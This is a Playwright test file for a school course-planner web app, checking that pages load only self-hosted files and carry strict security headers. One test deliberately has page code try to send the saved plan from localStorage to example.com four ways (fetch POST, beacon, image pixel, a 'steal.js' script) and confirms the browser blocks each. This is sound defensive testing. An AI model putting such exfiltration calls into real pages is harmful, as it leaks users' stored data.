// What makes the planner safe to put online.
// The page loads nothing from any other site, and the browser is told to stop it if it ever tries.
// The rules themselves are in app/_headers. Cloudflare sends them in production and tests/paths/serve.js sends them here.
// The same facts are also checked without a browser in tests/test-online.js.
const { test, expect, openApp } = require('./app');
const { SOPHOMORE, pdf } = require('./made-up');

test('everything the page needs comes from the planner itself, even when a PDF is read', async ({ page, baseURL }) => {
  const asked = [];
  page.on('request', r => asked.push(r.url()));
  await openApp(page);

  // The 3D library and the font are the planner's own files now.
  expect(asked).toContain(baseURL + '/vendor/three.min.js');
  expect(asked).toContain(baseURL + '/vendor/archivo-latin.woff2');
  expect(await page.evaluate(() => document.fonts.check('620 16px Archivo')), 'the Archivo font loaded').toBe(true);
  expect(await page.evaluate(() => getComputedStyle(document.body).fontFamily)).toMatch(/^"?Archivo/);

  // The PDF reader is only fetched when a student opens a PDF, and it comes from here too.
  expect(asked.some(u => u.includes('pdf')), 'no PDF reader until it is needed').toBe(false);
  // "I already go to Tech" opens a small screen with two ways in, and the first one opens the file picker.
  await page.locator('#tour').getByRole('button', { name: 'I already go to Tech' }).click();
  const picker = page.waitForEvent('filechooser');
  await page.locator('#tour').getByRole('button', { name: 'Upload my transcript' }).click();
  await (await picker).setFiles({ name: 'made-up-transcript.pdf', mimeType: 'application/pdf', buffer: pdf(SOPHOMORE) });
  await expect(page.getByRole('heading', { name: 'Check what I read' })).toBeVisible();
  expect(asked).toContain(baseURL + '/vendor/pdf.min.js');

  // Not one request went anywhere else. The guard in app.js checks this for every test, and this says it out loud.
  const elsewhere = asked.filter(u => !u.startsWith(baseURL + '/') && !/^(data|blob):/.test(u));
  expect(elsewhere, 'requests to other sites').toEqual([]);
});

test('the browser is told to block other sites, and it does', async ({ page, guard }) => {
  const first = await page.goto('/');
  const rules = first.headers()['content-security-policy'];
  expect(rules, 'the page arrives with its rules').toContain("default-src 'self'");
  expect(rules).toContain("connect-src 'self'");
  expect(first.headers()['x-content-type-options']).toBe('nosniff');
  expect(first.headers()['referrer-policy']).toBe('no-referrer');
  await page.waitForFunction(() => window.__t);

  // Pretend something went wrong and code on the page tried to send a plan to another site, four different ways.
  // Chrome refuses each one and says so in its console, which is the error this test expects.
  guard.allow(/Content Security Policy/);
  const tried = await page.evaluate(async () => {
    const refused = []; document.addEventListener('securitypolicyviolation', e => refused.push(e.blockedURI));
    const out = {};
    out.fetch = await fetch('https://example.com/collect', { method: 'POST', body: localStorage.getItem('bme3d-v2') || 'plan' }).then(() => 'sent', () => 'blocked');
    navigator.sendBeacon('https://example.com/beacon', 'plan'); // a beacon always says yes, so this one is judged by what the browser reports below
    out.image = await new Promise(done => { const i = new Image(); i.onload = () => done('sent'); i.onerror = () => done('blocked'); i.src = 'https://example.com/pixel.png?plan=1'; });
    out.script = await new Promise(done => { const s = document.createElement('script'); s.onload = () => done('ran'); s.onerror = () => done('blocked'); s.src = 'https://example.com/steal.js'; document.head.append(s); });
    // Code typed straight into the page cannot run either.
    const inline = document.createElement('script'); inline.textContent = 'window.__sneaked = true'; document.head.append(inline);
    out.inline = window.__sneaked ? 'ran' : 'blocked';
    await new Promise(r => setTimeout(r, 300));
    return { out, refused };
  });
  expect(tried.out).toEqual({ fetch: 'blocked', image: 'blocked', script: 'blocked', inline: 'blocked' });
  // The browser names each thing it refused.
  for (const address of ['https://example.com/collect', 'https://example.com/beacon', 'https://example.com/pixel.png', 'https://example.com/steal.js', 'inline']) expect(tried.refused.some(u => u.startsWith(address)), `the browser refused ${address}`).toBe(true);
  // The guard finishes this test by checking that none of those ever left the browser.
});

test('every file carries the rules, and the settings file itself is not handed out', async ({ request }) => {
  for (const file of ['/', '/ui.js', '/style.css', '/vendor/three.min.js', '/vendor/archivo-latin.woff2']) {
    const r = await request.get(file);
    expect(r.status(), file).toBe(200);
    expect(r.headers()['content-security-policy'], file).toContain("script-src 'self'");
    expect(r.headers()['x-frame-options'], file).toBe('DENY');
  }
  expect((await request.get('/_headers')).status()).toBe(404);
});
